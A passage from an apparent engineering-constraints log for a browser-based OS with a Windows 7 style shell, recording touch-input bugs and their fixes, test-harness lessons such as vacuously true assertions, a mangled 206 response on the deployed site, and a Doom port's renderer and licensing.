    claim that the gap was the chrome's and nothing else.

374. **A gesture decided by A timer that MAY NOT have run is A gesture that silently does NOT
    HAPPEN.** `TouchTrack.end` read only `this.kind`, and `kind` became `T_LONG` only in `tick` —
    which a host calls from `setTimeout`. So a long press was a right press only if the main thread
    was free enough to run a timer during the hold, and when it was not the same gesture came back
    as a TAP: no error, no counter, a context menu that just did not open. **On this OS that is NOT
    HYPOTHETICAL** — the kernel is a dedicated Worker precisely because the main thread takes long
    tasks (1, 3), and the measurement behind that is 52 of 20,000 syscalls past 10 ms. The fix is to
    re-test the threshold in `end` from the timestamps the record already carries, which makes
    `tick` an OPTIMISATION rather than a requirement: it still earns its keep, because `move` needs
    the track already marked to promote a hold into a grab. **It was found by A test double and NOT
    BY A BROWSER**, which is the general lesson. `bench/m35-touch/probe.mjs`'s `FakeEl` dispatches
    its events SYNCHRONOUSLY, so no timer can fire between a `touchstart` and a `touchend` and every
    chrome clause went red at once; a real Chrome holding a finger for 540 ms always gives the timer
    its chance, so no amount of browser driving would have shown it. The `TouchTrack` clauses beside
    it call `tick` explicitly and are blind to it by construction — that blindness is what the
    double was for. `--control end-ignores-elapsed` is the superseded body, kept verbatim, and it
    moves seven clauses. **The one that stays green is informative**: "sends NO mouse event" asserts
    an ABSENCE, and an absence survives a world where nothing is dispatched at all — so it is a
    clause about the SHAPE of a press and not about whether there is one. Two clauses beside it were
    vacuously green for the same reason and had to be tightened: `[].every(...)` is `true`, so a
    length is part of any claim made with it.

375. **An assertion that is vacuously true over an empty set is green in the world where nothing
    HAPPENED.** `[].every(f)` is `true` for every `f`, and so is `[].all()`, `all([])` and
    `min(...) >= floor` over no samples; a chain of equalities between two readings is true when
    neither reading moved because the gesture never fired. These are not weak clauses in the usual
    sense — they are clauses that cannot fail in the direction they are about. Three were found in
    one afternoon. `clause("a hold sends BUTTON 2", seen.every((e) => e.button === 2))` was green
    with `seen` empty, so a world that dispatched no press at all satisfied a clause about what a
    press carries. `clause("the menu is the SHELL's", a === b && c === d)` was green because
    nothing had opened. **The fix is to make the positive half part of the claim**: a count, a
    length, or the reading that must have MOVED, conjoined with the shape test. **And the way they
    Are found is A CONTROL's subset score and NOT A run that passes.** `--prove-failure` inverts a
    clause and it still fires; a control that declares the clauses it must move reports "declared
    7, moved 6" and names the one that did not — which is the only instrument here that points at
    the clause rather than at the subject. This is why a control's declaration is a named subset
    and not a count. **A clause asserting an absence is the deliberate exception and MUST be
    Labelled as one**: "sends NO mouse event" is supposed to survive a world where nothing is
    dispatched, because it is a claim about the SHAPE of a press and not about whether there is
    one. The two look identical in a diff, so the comment is what separates them.

376. **A hit target grown for A finger MUST grow outward, away from the controls it sits beside.**
    The coarse-pointer rule in `src/wm/aero.mjs` first grew the eight resize grips by setting their
    extents and nothing else, which grows them INWARD — and a grip is positioned at the frame's edge
    with `top: 0` / `left: 0`, so the new area lands on top of whatever the frame keeps near that
    edge. Measured against this skin's own numbers: `grip-n` at `TARGET_MIN_AA_PX` is 24 px over a
    `WIN_CAP_H` of 29 at z-index 3, and `.title-buttons` is z-index 2 — so **the close, maximize and
    minimize buttons were covered by a resize grip**, a press on Close resized the window instead of
    closing it, and 5 px of caption were left to drag by. The corners were worse: 44x44 over a
    `GRIP_CORNER_PX` of 10 takes 34 px of client area on both axes, which is the exact failure
    `#grips`' own comment warns about. **It affected A mouse too**, because `(pointer: coarse)` is a
    property of the device and not of the gesture. The fix is an outward offset per grip, and **the
    offset is the GROWTH and not the size** — target minus native extent — so the native edge stays
    where `src/wm/window.mjs` put it and only new area leaves the frame. That requires the native
    extents to have one definition, which is why `GRIP_N_PX` and `GRIP_CORNER_PX` moved into
    `src/abi.mjs` beside `WIN_CAP_H` and `WIN_INSET` (D37's reason, a second reader deriving from
    them). `GRIP_N_PX` is 4 and not `WIN_INSET`, because the top grip overlaps the caption's first
    few pixels by Windows 7's own geometry, so it needs its own term. **The cost is recorded and is
    The right way round**: an outward grip hangs over the desktop and over any window behind this
    one, so a press just outside a frame resizes it rather than reaching what is under it — which
    is the trade every touch window manager makes, and what it covers is empty desktop rather than
    this window's own controls. **What makes this A verification constraint and NOT A CSS one: EVERY
    Grip size assertion was green throughout.** A size says nothing about what a point lands on, and
    the clause that passed was worse than absent — `bench/m35-touch/probe.py`'s caption-drag clause
    measured `box[1]`, which an n-edge resize moves exactly as a drag does, so it scored a RESIZE as
    a successful drag. A layout clause MUST assert what a reader would actually hit, by hit-testing
    the point, and a drag clause MUST assert the size unchanged — a drag preserves `w`/`h` and a
    resize does not. 375 is the general form of the clause that lied.

377. **`isCoarsePrimary` and the CSS `(pointer: coarse)` query are two questions, AND A COMMENT
    Calling them one rule is wrong.** `src/wm/aero.mjs`'s media query asks `(pointer: coarse)`;
    `isCoarsePrimary` asks `(pointer: coarse) && !(any-pointer: fine)`. A comment in the stylesheet
    claimed they were "one rule in two vocabularies rather than two rules", and they are not: they
    disagree on exactly one device, a tablet with a mouse or trackpad paired, where the grips grow
    and the keyboard helper does not take focus. **That divergence is correct in both directions and
    Is the reason they MUST NOT be merged.** A grip is about the size of what is pointing, so a
    screen a hand can reach wants a big grip whatever else is plugged in. A keyboard helper is about
    where typed bytes should go, and a reader with a real keyboard should type into the window
    rather than into a hidden textarea. This is 365's `isCoarsePrimary`/`screenMustFill` split a
    second time — three questions, not one device test — and the lesson is that the falsifiable
    claim was in the COMMENT. A comment asserting two expressions are equivalent is a claim no check
    reads, so it must either be true on inspection or not be made.

378. **A TAP's COMPATIBILITY `mousedown` arrives after its `pointerup`, SO A handler split across
    The two families delivers up-THEN-Down and never an up at all.** `src/wm/winhost.mjs` sends
    `WPTR_DOWN` from `mousedown` deliberately — that is the only event carrying the click count
    (300) — and `WPTR_UP` from `pointerup`. For a mouse that is safe, because `pointerdown` precedes
    `mousedown`. For a touch it inverts: the measured order for a tap is `pointerdown`,
    `touchstart`, `pointerup`, `touchend`, and only THEN `mousedown`, `mouseup`, `click`. So one tap
    posted an UP, then a DOWN, and nothing after it. `WinMgr.feed` was left holding
    `{down: true}` for ever, and that field is what `DataObjects.beginDrag` gates on — so constraint
    244's "a drag needs a live press" passed with nothing on the screen, indefinitely, and any
    program tracking its own button state stayed pressed. **The discriminator is whether A pointer
    is
    Live and NOT any field of the event**: a compatibility `mousedown` is indistinguishable from a
    real one by its own fields in both engines, but it is the only one that arrives when no pointer
    is down, so `entry.pointerLive` — set in `pointerdown`, cleared in `pointerup` and
    `pointercancel` — is the test, and the missing UP is sent as the DOWN's partner. The click count
    stays the browser's, because the fix adds the other half of the pair rather than moving where a
    press comes from. **It was A tolerant clause that hid it**: the scroll clause asserted
    `pointers <= 3`, and an inequality cannot see an extra record or a missing one.

    **The general hazard, and it outlives touch: This was A latched boolean surviving the gesture
    That set it.** `WinMgr.pointer.down` could reach a state no mouse sequence produces — down with
    no up pending and no button held — so every reader of that field had a case its author never
    considered. Measured, there is exactly ONE today: `DataObjects.beginDrag` in
    `src/kernel/dataobj.mjs`, which is why the damage was bounded. The next reader will assume a
    down is always followed by an up, because for a mouse it always is. A field that records
    "a button is currently held" MUST be written by paired events from ONE event family, or the
    pairing MUST be reconstructed where the families cross — which is what `entry.pointerLive`
    does. Note also that `WinMgr.feed` clears the field when a `WEV_POINTER` is DROPPED
    (`src/kernel/wins.mjs`), so a full queue happened to unstick it: a recovery path nobody designed
    is not a defence, and relying on it would make the bug depend on queue pressure.

379. **An offscreen editing host is still in the tab order, AND `bytesForKey` is NOT A TEXT
    ENCODER.** Two defects in one element, both the kind that no screenshot shows. A `textarea` is
    focusable by default, so `aria-hidden="true"` alone left one invisible, aria-hidden stop per
    window in the sequential order: `Tab` from a taskbar button landed on an element a screen reader
    announces nothing for, with no way for the reader to see where focus went. `tabindex="-1"`
    removes it from the sequence and keeps `.focus()` working, which is the only route this element
    is meant to be reached by. Separately, the `beforeinput` path iterated code points — correctly,
    with `for..of` — and then encoded each through `bytesForKey`, which ends in
    `if (key.length === 1) return encode(key); return null`. `length` is UTF-16 code UNITS, so every
    non-BMP code point is two units, answered null, and was dropped by a `continue` **without even
    bumping `softText`** — while the comment three lines above promised "an emoji arrives as one key
    rather than as two halves of a surrogate pair". A code point that is not a named key is just its
    own UTF-8 bytes, so the text path encodes directly; the `keydown` path still asks `bytesForKey`,
    because there a key may be `Enter` or `Backspace` and those are not characters at all (299).
    **The shape worth keeping: A SILENT `continue` IS A swallowed failure.** Had the skip bumped a
    counter, the probe's own reading would have shown text entering and no bytes leaving.

385. **A ranged response can be rewritten between the origin and the kernel, so a 206 MUST be
    checked against its own `Content-Range`, and the page's own origin MUST recover rather than
    refuse.** A reader reported the deployed site refusing to boot in NORMAL Chrome while working
    in INCOGNITO:
    `MOUNT: /usr not mounted — ENODEV ... provider local failed its capability probe:
    wrong-byte-count (asked for 64 B, got 0 B)`, followed by
    `spawn /usr/bin/sh: ENOENT` — no `/usr`, so no programs.
    **The 206 did not come from the origin, and that is what names the layer if not yet the
    mechanism.** `wrong-byte-count` is reachable only on the 206 path, and the deployed origin
    sends no 206 at all: measured 2026-12-12 with a Chrome user agent against three paths,
    including the probe's own `entries[0]`, every answer was `HTTP/2 200` carrying the whole
    object, with no `Content-Range` and no `Accept-Ranges`. So the response was synthesised
    between the origin and this code, inside the reader's browser profile.
    **A header read off an edge-cached response is not the origin's policy, and this entry got
    that wrong once before it was corrected.** The same measurement first reported no
    `Cache-Control` at all on assets, and a paragraph was written here blaming a browser's
    heuristic caching for being able to hold a poisoned entry. Those responses all carried
    `cf-cache-status: HIT` and came from a PREVIOUS deploy; once a deploy purged the edge, the
    origin's own answer on the same paths is `public, max-age=0, must-revalidate`. `must-revalidate`
    with `max-age=0` means a browser may store but MUST revalidate, so heuristic freshness never
    applied and that explanation was never available. Read a header for a policy only from a
    response the edge did not serve from store.
    **Two candidates have been ruled out, and that is the useful part of this record.** An
    extension was the leading hypothesis and is WRONG: the reader reproduced the same refusal in
    normal Chrome with extensions disabled. The HTTP cache was measured not to reproduce it either
    (below) — though only with complete cache entries, so a truncated or sparse entry remains
    untested and is not covered by that measurement. The leading untested candidate is a service
    worker left registered at the domain by whatever was hosted there before this product: a
    worker at scope `/` intercepts every fetch, answers from Cache Storage, survives clearing
    cookies and cache, and does not exist in a private window — which fits every symptom reported.
    This product has never registered or shipped one (checked over all of history; `/sw.js` and
    `/service-worker.js` both 404), so it would not be this repository's worker.
    **The fix does not depend on which it is**, which is why it was made before the mechanism was
    known. A 206 that contradicts itself is not believed, whatever produced it.
    **The read path was silently worse than the probe.** `readRange`'s 206 branch had NO length
    test, so a 206 carrying 0 B returned 0 B as the object's CONTENTS — a module linking to
    nothing, an empty `/usr/bin/sh` — with nothing raised anywhere. A probe reads ONE object and a
    mount reads about 62, so the probe passing says nothing about the rest.
    **The test is against the header and NOT against the length asked for.** A read of
    `bytes=0-63` against a 20 B object is correctly answered `bytes 0-19/20` with 20 B, so
    comparing with the request would refuse a correct response. `servedLengthOf` parses the
    interval the response itself claims.
    **The recovery is the `rangeOptional` row's and reaches no other provider.** For `local` a
    mangled 206 refetches the whole object with `cache: "reload"` and slices — the path that row
    already exists for (D46) — and reports `PROBE.MANGLED`, never `PROBE.SLICED`, because a
    reader's browser rewriting a response is a different fact from an origin ignoring `Range` and
    a caller that cannot tell them apart cannot report either. For every other row a mangled 206
    is still `PROBE.SHORT` and still refuses: a recovery that reached a declaring-and-broken CDN
    would launder exactly the provider nobody should use. `cache: "reload"` is load-bearing — a
    retry served from the same cache would reproduce the fault and blame the origin.
    **What was measured and did NOT reproduce it**, recorded so it is not re-run: two browser
    launches over one profile against the deployment with the cache warm; the same with the cache
    filled by the PREVIOUS build and this build served on one origin
    (`bench/shell-landing/warm-cache.py --legacy-ref`). Both booted clean. The cache is a
    candidate the code must survive, not the established cause.
    **The deployed origin and the local server still disagree about caching, in three
    directions rather than two.** `scripts/serve.py` sends `no-store` by default, `--cacheable`
    sends nothing at all, and the deployed origin sends `public, max-age=0, must-revalidate` —
    which `--cacheable` was built to imitate and does not. `_headers` names no `Cache-Control` for
    assets, so that value is the host's default and not this repository's choice: it is invisible
    in a diff, which is the same objection constraint 341 raises about isolation. Making
    `--cacheable` send the measured value, and `_headers` state it so it is reviewable, is the
    honest close; it is not taken here, and the rig's own guard is why it can wait — it refuses an
    origin that stores nothing, so the one world it must not report on silently is already shut.
    **And the whole suite runs with the HTTP cache off**, which is why no registered check could
    have found any of this: `scripts/cdp.py`'s `clear_cache` issues `Network.setCacheDisabled`, and
    `cdp.Browser`'s profile is a `mkdtemp` removed on exit, so a disk cache could never survive
    into a second launch. `cdp.Browser(profile=)` and `scripts/serve.py --cacheable` exist for that
    rig — and `serve.py`'s default `no-store` means a local origin CANNOT warm a cache, which made
    the rig's first two runs report `0 of 8 clause(s) failed` over a world it had not built.
    `refuse_an_uncacheable_origin` is the correction: the rig now refuses instead of passing.
380. **A string a program draws for a reader to type or follow is an interface, and so is a
    document quoting one. It must be derived from what it names, or asserted against it. Parsing it
    and rendering it is not asserting it.**
    Three independent sightings in one tree in one day, across two milestones' code, which is what
    makes this a class and not three bugs. **A fourth widened the first clause**, and it came from
    the other end of the same interface: a de-shouting sweep lowercased `MILESTONES.md`'s citations
    of two verdicts the x-ray rigs print, so the document quoted output no reader could see and no
    `grep` over the probes could find. The entry had said a string a *program* draws; a document
    quoting a program's output is that interface read from the other side. It was committed in the
    week this was written, by a reader who had read it, which is the strongest evidence available
    that the rule is not obvious — and it was found by a case-fold comparison against the
    merge-base's copy of each file, not by the style gate, which scores a count and cannot see an
    exchange (`docs/PRACTICES.md` P18). **Written in sentence case deliberately**, against this
    file's shouted convention: `docs/STYLE.md` S3 asks for bold, the restyle that introduced it
    de-shouted this file's neighbours, and a ratchet an entry cannot be added under is a ratchet
    that has stopped meaning anything.
    **One: a lesson invited a reader to a path that does not exist.**
    `src/lessons/virtual-memory.txt:6`'s `try:` read `cat /usr/doc/lessons/virtual-memory.txt`.
    `LESSON_DIR` is `/usr/lessons` and `/usr/doc/lessons/` has no row in `USR_ENTRIES`, so the one
    command that lesson offered answered ENOENT. `src/views/strace.mjs:1162` parses the field and
    `:1881` draws it as `try it:  <try>`. It is the same defect M32's critic found and fixed in
    `/usr/doc/strace.txt`, surviving in a second file — a fixed instance is not a fixed class.
    **Two: 7 of the 12 `try:` lines could not be typed into this system's own shell.**
    `src/libos/shlex.mjs` takes one pipeline per line; six lessons joined their steps with `&&` and
    `windows-are-files` with `;`. Reproduce:
    `node -e "import('./src/libos/shlex.mjs').then(m=>m.parse('df && echo hi'))"` →
    `UsageError: && is not supported — one pipeline per line`.
    **Three: 24 man pages were committed against 4 manifest rows**, so `man cat` answered ENOENT
    over a file sitting in the repo. Caught by the pairing in `_landing_docs`,
    which derives the installed `doc/*` rows, the `src/doc/*.txt` stems
    on disk and the `bin/*` rows, and asserts the three agree — so no doc clause can go green over a
    page nobody can reach. In the same sweep `ps`'s own page named `taskmgr`, a program that tree
    does not have; it is `top`. That one is cited by sha rather than by path, because the path no
    longer holds it: `src/doc/ps.txt` carried it from `75912b7` and was corrected in `88b30cc`.
    **The test is whether a reader can type it or follow it.** A path, a command, a program name or
    a key drawn on a surface has a reader on the other end. Prose is what cannot be followed. The
    three sightings differ only in which field carried the string.
    **Derive before asserting: a derivation cannot go stale and an assertion can.** `strace` already
    does this correctly one field away — a lesson's `calls:` is resolved against the ABI's own
    names and an unknown one is counted bad, which is why no trace row is unexplained — and
    incorrectly for `try:` and `check:` in the same head, parsed by the same parser in the same
    function. The only difference is that one is checked.
    **CLAUDE.md's harness-honesty rule did not reach this, and that is the gap this constraint
    closes.** That rule requires a check be shown capable of failing; it says nothing about a field
    no check reads. A green suite over a reader-facing ENOENT is not a weakened check. It is an
    absent one, and the only symptom is a reader typing something that does not work.

381. **A synthesised right press does not replace the browser's own click, it arrives beside it —
    so the gesture does two things unless the click is swallowed.** Measured on a real taskbar
    button at a tablet viewport: one hold moved `jumpOpens` to 1, `buttonClicks` to 1 and
    `minimizes` to 1. The jump list opened and the window minimized, from one finger. The
    compatibility `mousedown`/`mouseup`/`click` for a stationary touch are dispatched after
    `touchend`, and `touch-action` does not suppress them for a press that never moved — it governs
    whether the browser claims the gesture for panning, which a motionless press is not. So the
    element's own `click` handler ran on top of the menu the hold had just opened. `wireLongPress`
    now installs a one-shot capture-phase `click` swallower at the lift: capture so it precedes the
    element's own bubble-phase handler, one-shot so a later real click is untouched, and removed on
    a `setTimeout(0)` in case no click arrives at all — a live swallower left behind would eat a
    reader's next tap. **This is the measure-before-assuming rule paying off twice.** The clause was
    written as a measurement precisely because `touch-action: none` made it plausible that compat
    events were already suppressed, and reasoning would have concluded they were. **And no clause
    about the menu opening could have found it**: `jumpOpens` rose in both worlds, the popup was
    present in both, and only a separate claim about what the gesture must NOT also do could see
    the difference. `--control no-click-swallow` moves exactly that one clause.

382. **A window the shell staged can be partly off the viewport before any input is driven, and a
    hit-test clause that lands there scores nothing rather than going red.** Measured at a tablet
    viewport, 1024x1366 at dpr 2: `src/bin/term.mjs` asks for `x: 160, y: 48` and the frame lands
    at `[461, 40, 640, 400]` on a 1024 px work area, so 77 px of it — the close box included — is
    outside the viewport. `document.elementFromPoint` answers `null` for a point off the viewport,
    so a clause asserting that a grip is reachable at a coarse pointer read as a miss with nothing
    thrown. **This is not a defect and not this milestone's doing**, proved two ways: the same box
    appears with `mobile=False`, and `fillAsks` is 0 at that size, so the phone rule in
    `WinHost.#create` never ran. `clampBox` in `src/wm/window.mjs` permits it by design — both of
    its bounds are on the left edge, so a window may hang off the right while `MIN_VISIBLE` px of
    title bar stay grabbable, which is Windows 7's own behaviour. The fix belongs in the harness:
    `bench/m35-touch/probe.py` drives the caption left and down before the hit tests, so the drag
    that proves a finger can move a window is also what brings the window into a state the grip
    clauses can be scored in, and `CHROME_POINTS` chooses a window whose close box is inside the
    viewport and refuses loudly with `candidates` and `viewport` when none is. **The shape worth
    keeping: a hit test over a viewport-relative point needs the point proved to be inside the
    viewport, or its miss is indistinguishable from the absence of the thing it looks for.**

383. **A touch gesture the page does not consume cannot be driven at all where the browser has a
    pan to claim, and the harness sees a dead socket rather than a failed gesture.** Measured on
    `.taskbar-band`, which is `touch-action: pan-x` because it is a real scroller (365): in the two
    worlds with no long-press wiring, `Input.dispatchTouchEvent type=touchStart` on a taskbar button
    is never acknowledged, the 30 s websocket timeout in `scripts/cdp.py` elapses, and the run dies
    with `cdp.CDPError: lost the channel to Chrome: timed out`. Three times each, and never in the
    clean run or in `--control no-click-swallow`, where the synthesised right press still cancels
    the stream. **The caption is the control for the reading**: the same absent wiring there
    completes normally, because `.aero-desktop .window` is `touch-action: none` and there is no pan
    to lose the stream to. So the cause is the pan and not the missing handler.
    **Three things follow, and the second is the one worth keeping.** A gesture whose delivery
    depends on the page consuming it MUST be the last one a phase drives, so a dead channel costs
    one clause and not a whole run. The two clauses that cannot be driven MUST go **absent rather
    than red** — neither was measured, and a red would be a claim about a jump list drawn from a
    dead socket — and absent MUST be declared per control, scored both ways, which is the same rule
    `--negative no-isolation` already follows: a control is satisfied by the measurement going away,
    and an undeclared disappearance is a stray. Forcing them red instead would have silently
    inverted `no-chrome-hold`'s own reasoning, which turns on three equalities staying green in a
    world where the hold did nothing. And a label registry is needed for the absent scoring to have
    anything to be absent from: `CLEAN_LABELS` in `bench/m35-touch/probe.py` is that list, as data
    and deliberately not read back from the run, for `PREFLIGHT_ROWS`' reason — **a run that
    quietly scores 23 of 23 looks better than one that scores 23 of 25.**
384. **A target floor applied to one kind of control is not applied to the others, and the ones a
    reader uses most are the ones nobody measured.** M35 grew the eight resize grips for a coarse
    pointer — 24 CSS px on an edge, 44 on a corner — and left the three title boxes and the tray at
    the sizes a mouse was given. Measured on a 390 px phone before the fix: close 48x19, maximize
    and minimize 29x19, a tray icon 20x20, every one of them under WCAG 2.2 SC 2.5.8's 24, while
    the taskbar button beside them was 108x34 and had always been reachable. **The close box is the
    single most-pressed control in the shell and it was the smallest thing on the screen.**

    The symptom was reported rather than caught: tapping the close box did nothing, and a long
    press on the caption was the only way to close a window. A miss on a 19 px target lands on the
    caption, and a hold there is the window menu (367) — so the menu was not a workaround a reader
    chose, it was the only gesture left.

    **The fix is `min-height` and not `height`, because a floor is what the success criterion
    specifies.** A minimum beats the `height: ${BTN_H}px` already declared without needing
    `!important` to say so, and the widths — `BTN_W` 29 and `CLOSE_W` 48 — already clear 24, so the
    `min-width` beside it guards them rather than changing them. **The caption MUST NOT grow to
    make room**: `WIN_CAP_H` is 29 and the kernel accounts a frame's border box from it (49, D37),
    so a taller caption under a media query would desync the blur accounting from what is drawn, in
    one engine and not the other. 24 fits inside 29 and 44 does not, which is why these take the AA
    floor where a corner grip takes the AAA one.

    **The gate could not have caught it and the new clauses are geometry, not gesture.** A
    dispatched tap lands on the exact midpoint of whatever it is given, so it succeeded against
    48x19 and would have gone on succeeding — a driver never misses, and the reported defect *is* a
    near miss. `--control title-boxes-ungrown` restores the shipped sizes and moves exactly the two
    size clauses while `a tap on the close box closes the window` stays green, which is the
    measurement that says the floors and the gesture are two subjects.

    **M35's own coverage hole is the general form, and it is worse than the missing floor.** Every
    tap clause in that gate was on a surface and every chrome clause was a hold, so 25 clauses and
    8 controls never once tapped a DOM button — the commonest thing a reader does to a window. The
    tap path had no clause because M35 had decided it was the browser's job (365, D48). **A
    decision to delegate is the thing that needs a clause, not the thing that excuses one.** The
    compat chain was in fact intact: measured on the close box, `pointerdown touchstart pointerup
    touchend mousedown mouseup click` all arrive trusted and uncancelled, and `click` is what every
    chrome button in this shell fires on.

    **And the first recon of this read a hidden window and reported the product broken.** A bare
    `querySelector('.window-close')` takes the first frame in document order, which is the
    `WROLE_DOCK` window — `display: none` by design, so its close box measures 0x0 and a tap at its
    midpoint lands on the desktop. `CHROME_SIZES` picks the topmost *visible* frame with
    `CHROME_POINTS`' own `width > 100` filter. The gate had this right already; only the recon did
    not, which is the direction that wastes an hour rather than shipping a defect.
386. **The shipped map is derived from a real IWAD and carries every lump a vanilla engine reads,
    and the licence argument that once forced it to be generated was answered by vendoring.** This
    entry said the opposite until M37's second pass. It described `be253fc:scripts/mkwad.py`
    writing eleven lumps with `SEGS`, `SSECTORS`, `NODES`, `REJECT` and `BLOCKMAP` empty, on the
    reasoning that those five are a node builder's output, that there is no node builder here, and
    that a raycaster over a sector's lines needs none of them. **What was falsified is the premise,
    not the arithmetic**: the owner asked for Doom as Doom was implemented, which is a BSP
    renderer, and a BSP renderer cannot be fed an empty `NODES`.
    **The licence half was settled by a decision rather than by a measurement.** The old text
    rejected Freedoom's data because it "would arrive by download, and this repository has no build
    step and vendors no binary it did not write". Freedoom is GPL and redistributable
    (<https://freedoom.github.io/>), the owner chose it over generated art and chose to keep the
    27.46 MB source IWAD in the repository, so the objection is retired by that choice and not by
    an argument. `scripts/trimwad.mjs` derives `src/share/doom/doom1.wad` from it — episode one and
    the art episode one names, 1,303 lumps and 7.01 MB — and `--check` is the byte drift gate, on
    `scripts/mkicons.py`'s precedent. The art is Freedoom's and not id Software's, which is a
    visible difference in every texture and sprite and is the price of the licence.
    **The generator and the first probe are deleted rather than annotated**, since a rig that can
    no longer be re-run is removed and its measurement cited from the commit holding it:
    `be253fc:scripts/mkwad.py` and `be253fc:bench/m37-doom/probe.mjs`, both readable with
    `git show`. A sha is a stabler citation than a working-tree path, which is why the address is
    written in that form here and not as a path the gate would resolve.

387. **A software renderer's cost is the half `fbtest` deliberately left open, and it is one order
    of magnitude under the channel's.** M33 priced the route from a process's bytes to a surface's
    pixels and used the cheapest per-pixel generator available, so that the generator would not
    hide the channel behind itself. `bench/m37-doom/assets.mjs` is the other half: 35 clauses over
    the real `renderFrame`, in plain node, reporting **486.8 fps at a frame mean of 2.0541 ms over
    297 segments, 91 subsectors and 168 visplanes a frame** on E1M1 on this machine. Against the
    28 ms pace that is about 13 times the budget.
    **The superseded figure measured a different renderer and is kept here as the correction.** This
    entry read 3061 fps at 0.3248 ms over 448.5 segments a frame, which was the raycaster of
    constraint 386's first pass — no BSP descent, no visplanes, no textures, no sprites. Quoting it
    beside the new one is the point: a 9.4x slowdown is what drawing the picture actually costs, and
    a figure carried forward across a rewrite of its own subject would have read as a regression in
    the channel.
    **Node has none of the browser's four real costs** — no `Atomics.wait` park, no `dataobj_set`
    crossing the SAB, no `putImageData`, no compositor — so the figure is a floor on the renderer
    and not a prediction of the product. What it rules out is a renderer of the wrong order of
    magnitude, which is the only thing a number taken before the page exists can rule out.
    **The rate is measured from a walking camera and not a fixed one.** A fixed view renders one
    set of segments every time, so the branch predictor learns it and the figure is the best case
    rather than the typical.

388. **A level is searched through the structures the format ships for searching it — the BSP for
    what is visible and the blockmap for what is solid — and both were owed by this entry's first
    pass.** It described `nearestHit` walking every line of the sector the ray is in, costing
    columns times lines-per-sector times portals-followed, priced by multiplying sector 0's line
    list twenty times over with the geometry unchanged. **That function no longer exists**, and the
    two things the old text named as owed are what replaced it.
    `renderFrame` descends `NODES` front-to-back from the root, which is the last node, clipping
    each `SEGS` run against a solid-range list and accumulating floors and ceilings as visplanes
    for a second pass. A frame touches 91 of E1M1's 682 subsectors, so the search is bounded by
    what is on screen and not by the map. Movement reads `BLOCKMAP` — a grid of per-cell line
    lists, offsets in shorts from the start of the lump — so a step tests the lines of the cells a
    bounding box touches and not a sector's whole list.
    **What replaced a priced early-out is a counted descent.** `assets.mjs` publishes `subsDrawn`
    and the page asserts the descent reached more than one subsector a frame, which an early-out
    that had stopped cutting could not satisfy; `bench/m37-doom/move.mjs` walks 5 real maps on a
    seeded path and asserts 0 one-sided lines crossed, checked by a segment intersection sharing no
    code with the mover.


389. **The window event ABI carries a key press and carries no key release, so a held direction
    cannot be read off the event stream.** `WEV_KEY` carries a byte count, up to four bytes and a
    keysym; there is no down-or-up field and no second record when the key comes back up. So a
    program cannot tell a key that is still held from a key that was pressed once, and the state
    `applyKey` writes has no event that would clear it.
    **The resolution is to clear every direction at the top of each frame**, which makes walking a
    repeat rather than a hold. A reader's own keyboard sends an auto-repeat while a key is held, so
    holding a direction does walk — at the keyboard's repeat rate, which is the platform's and not
    this program's.
    **Rejected: a timeout that infers a release.** It would need a threshold on the repeat interval,
    which is a setting the reader owns and no API publishes, and a reader with a slow repeat would
    stutter while a reader with a fast one would slide. Inventing a release the ABI never sent is
    the harness-honesty defect in the other direction: a program reporting movement nobody asked
    for.
    **What it costs, stated**: no strafe-while-turning, no run, and no diagonal that is not two
    taps. Closing it is an ABI change — a release record, or a `WKEY_UP` bit on `mods` — and it is
    not made here, because a released key is a fact every program would then have to handle and no
    other program needs it yet.

390. **The compatibility click count is not a fact every engine publishes, so a shell that reads
    only `event.detail` opens a row on a double tap in Blink and never opens one in WebKit.** The
    finger's own count MUST be carried beside it, as a FLOOR and never as a replacement.

    A reader on iOS Safari reported that no double tap on a desktop icon ever opened anything,
    however fast they tapped. Every clause in `bench/m35-touch/probe.py` was green, including one
    named "a double tap still opens a window", and the product was in fact dead on that reader's
    device.

    **What the two engines do.** Blink sets `mousedown.detail` to 1 and then 2 across a
    touch-derived double tap. WebKit leaves it at 1 for every tap, however the two are spaced. Measured here in
    emulated Chrome on a 390 px viewport, one boot per trial, with every compatibility mouse event
    on the desktop's own canvas recorded: at a 200 ms gap and a 3 px offset the chain is
    `mousedown 1, mouseup 1, click 1, mousedown 2, mouseup 2, click 2, dblclick 2` and a window
    opens; at a 450 ms gap `detail` stays 1 and nothing opens; at a 550 ms contact the press crosses
    `LONG_PRESS_MS` and is correctly a right press, which also resets the engine's counter. The
    reader's report is the WebKit column of that table and no run on this machine can produce it.

    **Why constraint 300 is not edited.** 300 says the count is the browser's and rides the down
    record only, and that is a statement about a MOUSE, where the interval is the reader's own
    system setting and a program timing two presses would disagree with every other application on
    their machine. It has no answer for a finger on an engine that publishes no count at all.
    `clickBits(event, floor)` in `src/wm/winhost.mjs` takes `Math.max` of the two, so where an
    engine counts the count is still the engine's and 300 stands unedited; where one does not, the
    gesture still reaches a program. The two can only disagree by the floor being the smaller, since
    `DOUBLE_TAP_MS` is the most generous cited window.

    **The threshold is cited and the distance is not a second constant.** `DOUBLE_TAP_MS` is 500,
    Windows' own `GetDoubleClickTime()` default, taken because the surface this OS presents is
    Windows 7's. GTK's `gtk-double-click-time` is 400 and Android's `getDoubleTapTimeout()` is 300;
    both are rejected as too tight for a finger aiming at an icon rather than a mouse already
    resting on one. The most generous CITED figure is taken rather than a wider one invented for a
    finger. The distance is `SLOP_PX`, because Android's own double-tap slop IS its touch slop
    (`DOUBLE_TAP_TOUCH_SLOP = TOUCH_SLOP`), so one number already answers "did the finger stay put"
    for both questions.

    **The count is taken from the PRESS and not from the lift**, which is the conventional
    definition and also the one a long contact cannot skew. A reader aiming at a 48 px icon holds
    each contact a few hundred ms, and charging that length against the window would fail the
    second of two 400 ms contacts 100 ms apart — a contact that is by definition not a hold, since
    anything over `LONG_PRESS_MS` is a menu.

    **Any other gesture breaks the run.** A tap, a hold and a tap are 500 ms apart at their presses,
    so without `TapCounter.reset` the menu's own gesture would hand the next tap a count of 2 and a
    reader would open a row they aimed to select. `reset` is the host's to call and is called for
    every lift that was not a tap, and for a second finger landing.

    **What the gate could not see, and why.** The suite drives Blink, which counts, so the one
    clause about the double tap was satisfied by the engine rather than by anything here —
    an assertion over a constant, in the shape `docs/PRACTICES.md` P3 names. Two changes close it:
    the clause now reads `stats.touchDoubles`, which `TapCounter` increments and nothing else does,
    so it is about the TRANSLATOR and not about the outcome; and `--control engine-counts-nothing`
    serves a tree whose `clickBits` ignores `event.detail` entirely, which is WebKit emulated inside
    Blink and is the only world on this machine where the floor is the only thing carrying the
